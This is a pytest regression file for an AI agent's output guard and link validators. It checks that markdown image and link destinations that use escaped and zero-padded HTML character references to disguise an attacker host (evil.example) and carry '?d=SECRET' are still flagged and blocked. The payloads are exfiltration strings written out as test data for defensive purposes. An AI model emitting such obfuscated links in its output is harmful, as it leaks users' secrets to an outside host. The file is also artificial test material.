"""Regressions for the round-14 middleware detection review: a markdown destination mixing a
backslash-escaped character reference with a plain one. CommonMark decodes both in one pass,
so "\\&sol;" stays the text "&sol;" while "&#64;" becomes "@"."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import BlocklistLinkValidator, ExfilLinkValidator, OutputGuard
from agentsec.sandbox.blocklist import Blocklist

_MIXED = [
    r"![x](https://ok.com\&sol;&#64;x.evil.example/?d=SECRET)",
    r"[details](https://ok.com\&sol;&#64;x.evil.example/?d=SECRET)",
    r"![x](https://ok.com\&sol;.x.evil.example&#47;?d=SECRET)",
    "![x][r]\n\n[r]: https://ok.com\\&sol;&#64;x.evil.example/?d=SECRET",
    "[d][r]\n\n[r]: <https://ok.com\\&sol;&#64;x.evil.example/?d=SECRET>",
    # markdown-it decodes zero-padded refs past the CommonMark 7/6 digit limits.
    r"![x](https://ok.com\&sol;&#00000064;x.evil.example/?d=SECRET)",
    r"![x](https://ok.com\&sol;&#x0000040;x.evil.example/?d=SECRET)",
    r"![x](https://ok.com\&sol;&#x00000040;x.evil.example/?d=SECRET)",
    r"[d](https://ok.com\&sol;&#00000064;x.evil.example/?d=SECRET)",
    r"![x](https://ok.com\&sol;.x.evil.example&#00000047;?d=SECRET)",
    "![x][r]\n\n[r]: https://ok.com\\&sol;&#x00000040;x.evil.example/?d=SECRET",
]


@pytest.mark.parametrize("text", _MIXED)
def test_escaped_and_plain_char_refs_do_not_hide_host(text: str) -> None:
    assert ExfilLinkValidator(["ok.com"]).check(text)
    result = OutputGuard.default(allowed_hosts=["ok.com"]).process(text)
    assert not result.allowed or "SECRET" not in result.text, result


@pytest.mark.parametrize("text", _MIXED)
def test_escaped_and_plain_char_refs_do_not_pass_blocklist(text: str) -> None:
    v = BlocklistLinkValidator(Blocklist.from_entries(domains=["evil.example"]))
    assert v.check(text)


def test_allowed_host_with_escaped_char_ref_still_passes() -> None:
    # "\&amp;" renders as the text "&amp;" in the query: the host is still ok.com.
    assert not ExfilLinkValidator(["ok.com"]).check(r"![x](https://ok.com/a?b=1\&amp;c=&#50;)")
